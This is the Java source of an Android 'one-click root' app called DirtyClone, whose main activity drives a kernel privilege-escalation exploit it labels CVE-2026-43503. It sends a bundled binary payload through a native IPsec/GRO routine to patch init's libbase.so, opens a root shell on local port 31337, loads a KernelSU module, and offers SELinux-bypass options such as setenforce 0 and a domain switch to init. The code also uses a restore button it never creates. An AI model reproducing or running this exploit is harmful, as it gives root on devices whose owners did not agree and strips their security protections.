package com.example.dirtyclone;

import android.app.Activity;
import android.app.AlertDialog;
import android.content.Intent;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Looper;
import android.os.PowerManager;
import android.os.SystemClock;
import android.util.Log;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import com.dirty.clone.Native;
import com.google.android.material.bottomnavigation.BottomNavigationView;
import com.google.android.material.card.MaterialCardView;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.DatagramSocket;
import java.net.InetAddress;

public final class DirtyCloneActivity extends Activity {
    private static final String STATE_OUTPUT = "dirtyclone.output";
    private static final String STATE_START_ENABLED = "dirtyclone.startEnabled";
    private static final String STATE_RESTORE_ENABLED = "dirtyclone.restoreEnabled";
    private static final String STATE_RUN_CONSUMED = "dirtyclone.runConsumed";
    private static final String PREFS = "dirtyclone.state";
    private static final String PREF_ATTEMPT_BOOT_ID = "attempt.bootId";
    private static final long REQUIRED_BOOT_STABLE_MS = 30_000L;
    private static final long MAX_BOOT_WAIT_MS = 120_000L;
    private static final String SHIZUKU_PKG = "moe.shizuku.privileged.api";
    private static final String SHIZUKU_PLAY_URL = "https://play.google.com/store/apps/details?id=" + SHIZUKU_PKG;
    private static final String SHIZUKU_GITHUB_URL = "https://github.com/RikkaApps/Shizuku/releases";

    private static final byte[] GRO_KEY = new byte[] {
            0x53,0x48,0x49,0x46,0x54,0x5f,0x4b,0x45,0x59,0x5f,
            0x50,0x4f,0x43,0x21,0x21,0x21,(byte)0xca,(byte)0xfe,(byte)0xba,(byte)0xbe
    };

    private TextView output;
    private TextView statusText;
    private Button startButton;
    private Button autoRootButton;
    private Button restoreButton;
    private Button wirelessButton;
    private Button installShizukuButton;
    private Button probeButton;
    private LinearLayout homeContainer;
    private LinearLayout logsContainer;
    private LinearLayout historyContainer;
    private LinearLayout aboutContainer;
    private TextView historyView;
    private TextView kernelValue, exploitValue, modelValue, fingerprintValue, selinuxValue, compatValue;

    private volatile Sa heldSa;
    private volatile PowerManager.WakeLock exploitWakeLock;
    private boolean runConsumed;

    private String bootId() {
        try (BufferedReader r = new BufferedReader(
                new FileReader("/proc/sys/kernel/random/boot_id"))) {
            String id = r.readLine();
            return id == null ? null : id.trim();
        } catch (Throwable ignored) {
            return null;
        }
    }

    private boolean attemptAlreadyRecordedForThisBoot() {
        String id = bootId();
        String previous = getSharedPreferences(PREFS, MODE_PRIVATE)
                .getString(PREF_ATTEMPT_BOOT_ID, null);
        return id != null && id.equals(previous);
    }

    private void recordAttemptForThisBoot() {
        String id = bootId();
        if (id != null) {
            getSharedPreferences(PREFS, MODE_PRIVATE)
                    .edit().putString(PREF_ATTEMPT_BOOT_ID, id).apply();
        }
    }

    private String readKernelRelease() {
        String v = System.getProperty("os.version");
        if (v != null && !v.isEmpty()) return v;
        try (BufferedReader r = new BufferedReader(new FileReader("/proc/version"))) {
            String line = r.readLine();
            if (line == null) return "";
            String[] parts = line.split("\\s+");
            if (parts.length >= 3) return parts[2];
        } catch (Throwable ignored) {}
        return "";
    }

    private String detectKmi(String uname) {
        if (uname == null) return null;
        String u = uname.toLowerCase();
        if (u.contains("5.15") && u.contains("android13")) return "android13-5.15";
        if (u.contains("5.15") && u.contains("android14")) return "android14-5.15";
        if (u.contains("6.1") && u.contains("android14")) return "android14-6.1";
        if (u.contains("6.6")) return "android15-6.6";
        if (u.contains("6.12")) return "android16-6.12";
        if (u.contains("6.18")) return "android17-6.18";
        return null;
    }

    private void preStageKsuModule() {
        if (!RootConfig.preStageKo) {
            report("Pre-stage skipped by Extras config\n");
            return;
        }
        try {
            String uname = readKernelRelease();
            report("Pre-stage kernel: [" + uname + "]\n");
            String kmi = detectKmi(uname);
            if (kmi == null) {
                report("Pre-stage: unsupported kernel " + uname + "\n");
                return;
            }
            String assetName = "ksu/aarch64_" + kmi + "_kernelsu.ko";
            File sdDir = new File("/sdcard/Download/shark");
            if (!sdDir.exists()) sdDir.mkdirs();
            File dst = new File(sdDir, "kernelsu.ko");
            try (InputStream in = getAssets().open(assetName);
                 OutputStream out = new java.io.FileOutputStream(dst)) {
                byte[] buf = new byte[8192];
                int n;
                while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
            }
            report("Pre-staged " + kmi + " -> " + dst.getAbsolutePath()
                    + " (" + dst.length() + " bytes)\n");
        } catch (Throwable t) {
            report("Pre-stage failed: " + t + "\n");
        }
    }

    private byte[] readCore() throws Exception {
        try (InputStream in = getAssets().open("dc_payload_core.bin")) {
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] b = new byte[2048];
            for (int n; (n = in.read(b)) != -1; ) out.write(b, 0, n);
            return out.toByteArray();
        }
    }

    private static final class Sa implements AutoCloseable {
        IpSecTransform transform;
        IpSecManager.UdpEncapsulationSocket encap;
        IpSecManager.SecurityParameterIndex spi;
        public void close() {
            try { if (transform != null) transform.close(); } catch (Throwable ignored) {}
            try { if (spi != null) spi.close(); } catch (Throwable ignored) {}
            try { if (encap != null) encap.close(); } catch (Throwable ignored) {}
        }
    }

    private Sa newSa() throws Exception {
        IpSecManager ipsec = (IpSecManager) getSystemService(IPSEC_SERVICE);
        if (ipsec == null) throw new IllegalStateException("IpSecManager unavailable");
        Sa sa = new Sa();
        sa.encap = ipsec.openUdpEncapsulationSocket();
        InetAddress lo = InetAddress.getByName("127.0.0.1");
        sa.spi = ipsec.allocateSecurityParameterIndex(lo);
        int senderPort;
        try (DatagramSocket s = new DatagramSocket()) {
            senderPort = s.getLocalPort();
        }
        sa.transform = new IpSecTransform.Builder(this)
                .setAuthenticatedEncryption(new IpSecAlgorithm(
                        IpSecAlgorithm.AUTH_CRYPT_AES_GCM, GRO_KEY, 128))
                .setIpv4Encapsulation(sa.encap, senderPort)
                .buildTransportModeTransform(lo, sa.spi);
        return sa;
    }

    private void acquireExploitWakeLock() {
        PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
        if (pm == null) return;
        PowerManager.WakeLock old = exploitWakeLock;
        if (old != null && old.isHeld()) return;
        PowerManager.WakeLock lock = pm.newWakeLock(
                PowerManager.PARTIAL_WAKE_LOCK, "DirtyClone:exploit");
        lock.setReferenceCounted(false);
        lock.acquire();
        exploitWakeLock = lock;
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
    }

    private void releaseExploitWakeLock() {
        PowerManager.WakeLock lock = exploitWakeLock;
        exploitWakeLock = null;
        if (lock != null) {
            try { if (lock.isHeld()) lock.release(); } catch (Throwable ignored) {}
        }
        Runnable clearScreenFlag = () -> {
            try {
                getWindow().clearFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
            } catch (Throwable ignored) {}
        };
        if (Looper.myLooper() == Looper.getMainLooper()) {
            clearScreenFlag.run();
        } else {
            runOnUiThread(clearScreenFlag);
        }
    }

    private boolean bootCompleted() {
        Process p = null;
        try {
            p = Runtime.getRuntime().exec(new String[] {"/system/bin/getprop", "sys.boot_completed"});
            try (BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()))) {
                String value = r.readLine();
                return "1".equals(value == null ? "" : value.trim());
            } finally {
                if (p != null) p.destroy();
            }
        } catch (Throwable ignored) {
            return false;
        }
    }

    private void waitForDeviceSettle() throws InterruptedException {
        boolean reported = false;
        long stableSince = -1L;
        final long waitStarted = SystemClock.elapsedRealtime();
        for (;;) {
            long elapsed = SystemClock.elapsedRealtime();
            long waited = elapsed - waitStarted;
            if (bootCompleted()) {
                if (stableSince < 0L) stableSince = elapsed;
                if (elapsed - stableSince >= REQUIRED_BOOT_STABLE_MS) return;
            } else {
                stableSince = -1L;
            }
            if (!reported) {
                report("Waiting for boot settle (up to "
                        + (MAX_BOOT_WAIT_MS / 1000) + "s)...\n");
                reported = true;
            }
            if (waited >= MAX_BOOT_WAIT_MS) {
                throw new IllegalStateException("device did not reach boot completion");
            }
            Thread.sleep(1000L);
        }
    }

    private void runAutoRoot(boolean preExploitDone) {
        report("\n--- Starting AutoRoot (KSU-Next late-load) ---\n");
        new Thread(() -> {
            try {
                AutoRoot.Result res = AutoRoot.run(
                        getApplicationContext(),
                        line -> report(line + "\n"),
                        preExploitDone
                );
                report("\n=== AutoRoot Summary ===\n"
                        + "Phase: " + res.phase + "\n"
                        + "KMI: " + res.kmi + "\n"
                        + "SELinux path: " + res.selinuxPath + "\n"
                        + "late-load rc: " + res.lateLoadRc + "\n"
                        + "Success: " + res.success + "\n");
                HistoryStore.append(getApplicationContext(),
                        "AutoRoot kmi=" + res.kmi + " selinux=" + res.selinuxPath
                                + " rc=" + res.lateLoadRc + " success=" + res.success);
            } catch (Throwable t) {
                report("AutoRoot ERROR: " + t + "\n");
                Log.e("DirtyClone", "AutoRoot failed", t);
            }
        }, "autoroot").start();
    }

    private void startExploit() {
        if (runConsumed) {
            report("\nThis boot has already had one DirtyClone attempt; reboot before trying again.\n");
            return;
        }
        runConsumed = true;
        recordAttemptForThisBoot();
        acquireExploitWakeLock();
        startButton.setEnabled(false);
        report("\n--- DirtyClone run ---\n");
        new Thread(() -> {
            boolean live = false;
            boolean attemptCommitted = false;
            try {
                waitForDeviceSettle();
                recordAttemptForThisBoot();
                attemptCommitted = true;
                Sa previous = heldSa;
                heldSa = null;
                if (previous != null) previous.close();
                byte[] core = readCore();
                Sa sa = newSa();
                boolean retainSa = false;
                try {
                    report("SA spi=" + Integer.toHexString(sa.spi.getSpi())
                            + " port=" + sa.encap.getPort() + "\n");
                    String out = Native.nativeGroRelay(
                            sa.encap.getPort(), sa.spi.getSpi(), core, 1);
                    report(out + "\n");
                    live = out != null && out.contains("entry LIVE");
                    if (out != null && (out.contains("entry LIVE")
                            || out.contains("entry WAIT_TIMEOUT"))) {
                        report("in-place restore disabled; reboot to clear the transient patch\n");
                    }
                } finally {
                    if (!retainSa) sa.close();
                }
            } catch (Throwable t) {
                report("ERROR: " + t + "\n");
                Log.e("DirtyClone", "run failed", t);
            } finally {
                releaseExploitWakeLock();
            }
            final boolean ok = live;
            final boolean retryable = !attemptCommitted;
            runOnUiThread(() -> {
                if (retryable) {
                    runConsumed = false;
                    startButton.setEnabled(true);
                    report("\nPreflight did not complete; no exploit attempt was recorded. "
                            + "You can retry without reboot.\n");
                } else {
                    startButton.setEnabled(false);
                }
                restoreButton.setEnabled(false);
                if (ok) {
                    report("\nPayload is live; in-place restore is disabled for stability. Reboot to clear the transient page-cache patch.\n"
                            + "Root shell is listening on 127.0.0.1:31337 (uid 0, u:r:shell:s0).\n"
                            + "  Termux:  toybox nc 127.0.0.1 31337\n"
                            + "  adb:     adb shell 'toybox nc 127.0.0.1 31337'\n");
                    HistoryStore.append(getApplicationContext(), "exploit entry LIVE");
                }
            });

            if (ok) {
                runAutoRoot(true);
            }
        }, "dirtyclone").start();
    }

    private void restore() {
        restoreButton.setEnabled(false);
        report("\nIn-place restore is disabled for stability. Reboot the device to clear the transient page-cache patch.\n");
    }

    private boolean isShizukuInstalled() {
        try {
            getPackageManager().getPackageInfo(SHIZUKU_PKG, 0);
            return true;
        } catch (Throwable t) {
            return false;
        }
    }

    private void updateShizukuStatus() {
        if (ShizukuBridge.isAuthorized()) {
            statusText.setText("Shizuku authorized\nConnected to Shizuku — ready to root");
            statusText.setBackgroundColor(0xFF2E7D32);
            installShizukuButton.setVisibility(View.GONE);
        } else if (ShizukuBridge.isBinderAlive()) {
            statusText.setText("Shizuku running — permission needed");
            statusText.setBackgroundColor(0xFFFFA000);
            installShizukuButton.setVisibility(View.GONE);
            ShizukuBridge.requestPermission();
        } else if (isShizukuInstalled()) {
            statusText.setText("Shizuku installed but not running\nStart Shizuku (ADB / Wireless Debugging)");
            statusText.setBackgroundColor(0xFFFFA000);
            installShizukuButton.setVisibility(View.GONE);
        } else {
            statusText.setText("Shizuku not installed\nInstall Shizuku to enable Wireless ADB / shell tools");
            statusText.setBackgroundColor(0xFF9E9E9E);
            installShizukuButton.setVisibility(View.VISIBLE);
        }
    }

    private void openShizukuInstall() {
        Intent play = new Intent(Intent.ACTION_VIEW, Uri.parse(SHIZUKU_PLAY_URL));
        try {
            startActivity(play);
        } catch (Throwable t) {
            Intent gh = new Intent(Intent.ACTION_VIEW, Uri.parse(SHIZUKU_GITHUB_URL));
            try { startActivity(gh); } catch (Throwable ignored) {}
        }
    }

    private View makeRow(String title, String subtitle, View.OnClickListener onClick) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setPadding(16, 16, 16, 16);
        TextView tv = new TextView(this);
        tv.setText(title + (subtitle == null || subtitle.isEmpty() ? "" : "\n" + subtitle));
        row.addView(tv);
        row.setOnClickListener(onClick);
        return row;
    }

    private MaterialCardView makeInfoCard() {
        MaterialCardView card = new MaterialCardView(this);
        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setPadding(16, 16, 16, 16);

        kernelValue = addInfoRow(ll, "Kernel version", readKernelRelease());
        exploitValue = addInfoRow(ll, "Exploit", detectKmi(readKernelRelease()) != null ? "Supported" : "Unsupported device");
        modelValue = addInfoRow(ll, "Device model", Build.MODEL);
        fingerprintValue = addInfoRow(ll, "System fingerprint", Build.FINGERPRINT);
        selinuxValue = addInfoRow(ll, "SELinux status", readSelinux());
        compatValue = addInfoRow(ll, "Compatibility", "Unknown");

        card.addView(ll);
        return card;
    }

    private TextView addInfoRow(LinearLayout parent, String label, String value) {
        TextView tv = new TextView(this);
        tv.setText(label + "\n" + value);
        tv.setTextSize(12f);
        tv.setPadding(0, 8, 0, 8);
        parent.addView(tv);
        return tv;
    }

    private String readSelinux() {
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"getprop", "ro.boot.selinux"});
            try (BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()))) {
                String s = r.readLine();
                if (s != null && !s.trim().isEmpty()) return s.trim();
            }
        } catch (Throwable ignored) {}
        return "unknown";
    }

    private void runCompatibilityProbe() {
        report("--- Compatibility probe ---\n");
        new Thread(() -> {
            try {
                String uname = readKernelRelease();
                String kmi = detectKmi(uname);
                if (kmi == null) {
                    RootConfig.compatStatus = 3;
                    report("Probe: unsupported kernel\n");
                } else {
                    RootConfig.compatStatus = 1;
                    report("Probe: KMI " + kmi + " supported -> Vulnerable (assumed)\n");
                }
            } catch (Throwable t) {
                RootConfig.compatStatus = 3;
                report("Probe error: " + t + "\n");
            }
            runOnUiThread(() -> {
                updateCompatStatusUI();
                startButton.setEnabled(RootConfig.compatStatus == 1 || RootConfig.compatStatus == 0);
            });
        }).start();
    }

    private void updateCompatStatusUI() {
        String txt;
        switch (RootConfig.compatStatus) {
            case 1: txt = "Vulnerable (probe passed)"; break;
            case 2: txt = "Patched (probe failed)"; break;
            case 3: txt = "Inconclusive"; break;
            default: txt = "Unknown"; break;
        }
        if (compatValue != null) compatValue.setText("Compatibility\n" + txt);
    }

    private void showRootManagerDialog() {
        final String[] managers = {"KernelSU-Next", "KernelSU", "SukiSU Ultra", "BakaSU", "FinaSU"};
        int checked = 0;
        for (int i = 0; i < managers.length; i++) {
            if (managers[i].equals(RootConfig.manager)) { checked = i; break; }
        }
        new AlertDialog.Builder(this)
                .setTitle("Root manager")
                .setSingleChoiceItems(managers, checked, (d, which) -> {
                    RootConfig.manager = managers[which];
                    report("Root manager set: " + RootConfig.manager + "\n");
                    d.dismiss();
                })
                .setPositiveButton("Download manager", (d, w) -> {
                    String url = "https://github.com/KernelSU-Next/KernelSU-Next/releases";
                    try { startActivity(new Intent(Intent.ACTION_VIEW, Uri.parse(url))); } catch (Throwable ignored) {}
                })
                .setNegativeButton("Cancel", null)
                .show();
    }

    private void showExtrasDialog() {
        final String[] labels = {
                "Approach 1: setenforce 0",
                "Approach 2: magiskpolicy --live",
                "Approach 3: domain switch (u:r:init:s0)",
                "Approach 4A: @dfi_init finit_module (JNI)",
                "Pre-stage kernelsu.ko to /sdcard/Download/shark",
                "Protect critical partitions (BLKROSET)",
                "Disable all KSU modules before load",
                "Soft reboot after late-load",
                "Vendor modprobe domain fallback"
        };
        final boolean[] states = {
                RootConfig.useSetenforce,
                RootConfig.useMagiskPolicy,
                RootConfig.useDomainSwitch,
                RootConfig.useApproach4A,
                RootConfig.preStageKo,
                RootConfig.protectPartitions,
                RootConfig.disableKsuModules,
                RootConfig.softRebootAfter,
                RootConfig.vendorModprobeFallback
        };
        new AlertDialog.Builder(this)
                .setTitle("Extras")
                .setMultiChoiceItems(labels, states, (d, which, isChecked) -> {
                    switch (which) {
                        case 0: RootConfig.useSetenforce = isChecked; break;
                        case 1: RootConfig.useMagiskPolicy = isChecked; break;
                        case 2: RootConfig.useDomainSwitch = isChecked; break;
                        case 3: RootConfig.useApproach4A = isChecked; break;
                        case 4: RootConfig.preStageKo = isChecked; break;
                        case 5: RootConfig.protectPartitions = isChecked; break;
                        case 6: RootConfig.disableKsuModules = isChecked; break;
                        case 7: RootConfig.softRebootAfter = isChecked; break;
                        case 8: RootConfig.vendorModprobeFallback = isChecked; break;
                    }
                })
                .setPositiveButton("OK", (d, w) -> report("Extras saved\n"))
                .setNegativeButton("Cancel", null)
                .show();
    }

    private void showManualDialog() {
        String manual =
                "1. Install the KernelSU-Next Manager APK first.\n" +
                "2. Install and start Shizuku (Wireless Debugging / ADB) if you want shell tools.\n" +
                "3. Tap One-click root.\n" +
                "4. DirtyClone patches libbase.so ~LogMessage in init (CVE-2026-43503),\n" +
                "   then AutoRoot runs ksu_autoload.sh and loads kernelsu.ko via ksud late-load.\n" +
                "5. If shell SELinux blocks loading, AutoRoot falls back to Approach 4A\n" +
                "   (@dfi_init finit_module in init context).\n" +
                "6. Temporary root: reboot clears the page-cache patch.\n" +
                "7. Do not enable KernelSU modules while Magisk is active.";
        new AlertDialog.Builder(this)
                .setTitle("Manual")
                .setMessage(manual)
                .setPositiveButton("OK", null)
                .show();
    }

    private void refreshHistory() {
        StringBuilder sb = new StringBuilder();
        for (String l : HistoryStore.load(this)) sb.append(l).append('\n');
        if (sb.length() == 0) sb.append("No history yet.\n");
        historyView.setText(sb.toString());
    }

    @Override public void onCreate(Bundle state) {
        super.onCreate(state);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(24, 24, 24, 24);

        MaterialCardView statusCard = new MaterialCardView(this);
        statusText = new TextView(this);
        statusText.setTextSize(14f);
        statusText.setPadding(24, 24, 24, 24);
        statusCard.addView(statusText);
        root.addView(statusCard);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);

        wirelessButton = new Button(this);
        wirelessButton.setText("Wireless ADB");
        wirelessButton.setOnClickListener(v -> {
            try {
                startActivity(new Intent("android.settings.WIRELESS_DEBUGGING_SETTINGS"));
            } catch (Throwable t) { report("wireless settings: " + t + "\n"); }
        });
        row.addView(wirelessButton, new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        startButton = new Button(this);
        startButton.setText("One-click root");
        startButton.setOnClickListener(v -> startExploit());
        row.addView(startButton, new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        autoRootButton = new Button(this);
        autoRootButton.setText("AutoRoot only");
        autoRootButton.setOnClickListener(v -> runAutoRoot(false));
        row.addView(autoRootButton, new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        root.addView(row);

        installShizukuButton = new Button(this);
        installShizukuButton.setText("Install Shizuku");
        installShizukuButton.setVisibility(View.GONE);
        installShizukuButton.setOnClickListener(v -> openShizukuInstall());
        root.addView(installShizukuButton);

        probeButton = new Button(this);
        probeButton.setText("Check compatibility");
        probeButton.setOnClickListener(v -> runCompatibilityProbe());
        root.addView(probeButton);

        Button recoveryButton = new Button(this);
        recoveryButton.setText("Recovery (disable KSU modules)");
        recoveryButton.setOnClickListener(v -> {
            RootConfig.disableKsuModules = true;
            report("Recovery mode: KSU modules will be disabled on next AutoRoot\n");
        });
        root.addView(recoveryButton);

        homeContainer = new LinearLayout(this);
        homeContainer.setOrientation(LinearLayout.VERTICAL);
        logsContainer = new LinearLayout(this);
        logsContainer.setOrientation(LinearLayout.VERTICAL);
        historyContainer = new LinearLayout(this);
        historyContainer.setOrientation(LinearLayout.VERTICAL);
        aboutContainer = new LinearLayout(this);
        aboutContainer.setOrientation(LinearLayout.VERTICAL);

        homeContainer.addView(makeRow("Root manager", RootConfig.manager, v -> showRootManagerDialog()));
        homeContainer.addView(makeRow("Extras", "SELinux fallbacks, Approach 4A, pre-stage .ko", v -> showExtrasDialog()));
        homeContainer.addView(makeRow("Manual", "First steps, features and troubleshooting", v -> showManualDialog()));
        homeContainer.addView(makeInfoCard());

        output = new TextView(this);
        output.setTextIsSelectable(true);
        output.setTextSize(11f);
        ScrollView scroll = new ScrollView(this);
        scroll.addView(output);
        logsContainer.addView(scroll, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.MATCH_PARENT));

        historyView = new TextView(this);
        historyView.setTextIsSelectable(true);
        historyView.setTextSize(12f);
        historyContainer.addView(historyView);

        TextView about = new TextView(this);
        about.setText("DirtyClone\nCVE-2026-43503\nShizuku + KernelSU-Next auto-loader\n");
        about.setTextSize(12f);
        aboutContainer.addView(about);

        LinearLayout contentArea = new LinearLayout(this);
        contentArea.setOrientation(LinearLayout.VERTICAL);
        contentArea.addView(homeContainer, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.MATCH_PARENT));
        contentArea.addView(logsContainer, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.MATCH_PARENT));
        contentArea.addView(historyContainer, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.MATCH_PARENT));
        contentArea.addView(aboutContainer, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.MATCH_PARENT));

        root.addView(contentArea, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));

        homeContainer.setVisibility(View.VISIBLE);
        logsContainer.setVisibility(View.GONE);
        historyContainer.setVisibility(View.GONE);
        aboutContainer.setVisibility(View.GONE);

        BottomNavigationView nav = new BottomNavigationView(this);
        nav.getMenu().add(0, 1, 0, "Home");
        nav.getMenu().add(0, 2, 1, "Logs");
        nav.getMenu().add(0, 3, 2, "History");
        nav.getMenu().add(0, 4, 3, "About");
        nav.setOnItemSelectedListener(item -> {
            int id = item.getItemId();
            report("nav click id=" + id + "\n");
            homeContainer.setVisibility(id == 1 ? View.VISIBLE : View.GONE);
            logsContainer.setVisibility(id == 2 ? View.VISIBLE : View.GONE);
            historyContainer.setVisibility(id == 3 ? View.VISIBLE : View.GONE);
            aboutContainer.setVisibility(id == 4 ? View.VISIBLE : View.GONE);
            if (id == 3) refreshHistory();
            return true;
        });
        root.addView(nav, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT));

        setContentView(root);

        runConsumed = attemptAlreadyRecordedForThisBoot();

        if (state != null && state.containsKey(STATE_OUTPUT)) {
            output.setText(state.getString(STATE_OUTPUT, ""));
            runConsumed |= state.getBoolean(STATE_RUN_CONSUMED, false);
            startButton.setEnabled(!runConsumed && state.getBoolean(STATE_START_ENABLED, true));
            restoreButton.setEnabled(state.getBoolean(STATE_RESTORE_ENABLED, false));
        } else {
            report("Ready.\n");
        }

        preStageKsuModule();
        updateShizukuStatus();
        updateCompatStatusUI();

        if (getIntent() != null && getIntent().getBooleanExtra("restore", false)) {
            getIntent().removeExtra("restore");
            root.post(this::restore);
        }

        if (RootConfig.compatStatus == 2) {
            startButton.setEnabled(false);
            report("Compatibility: patched — One-click root disabled\n");
        }
    }

    @Override protected void onResume() {
        super.onResume();
        updateShizukuStatus();
    }

    @Override protected void onSaveInstanceState(Bundle outState) {
        outState.putString(STATE_OUTPUT, output == null ? "" : output.getText().toString());
        outState.putBoolean(STATE_START_ENABLED, startButton == null || startButton.isEnabled());
        outState.putBoolean(STATE_RESTORE_ENABLED, restoreButton != null && restoreButton.isEnabled());
        outState.putBoolean(STATE_RUN_CONSUMED, runConsumed);
        super.onSaveInstanceState(outState);
    }

    @Override protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        if (intent.getBooleanExtra("restore", false)) {
            restore();
        }
    }

    @Override protected void onDestroy() {
        releaseExploitWakeLock();
        Sa previous = heldSa;
        heldSa = null;
        if (previous != null) previous.close();
        super.onDestroy();
    }

    void report(String message) {
        Log.i("DirtyClone", message == null ? "" : message);
        runOnUiThread(() -> output.append(message == null ? "" : message));
    }
}
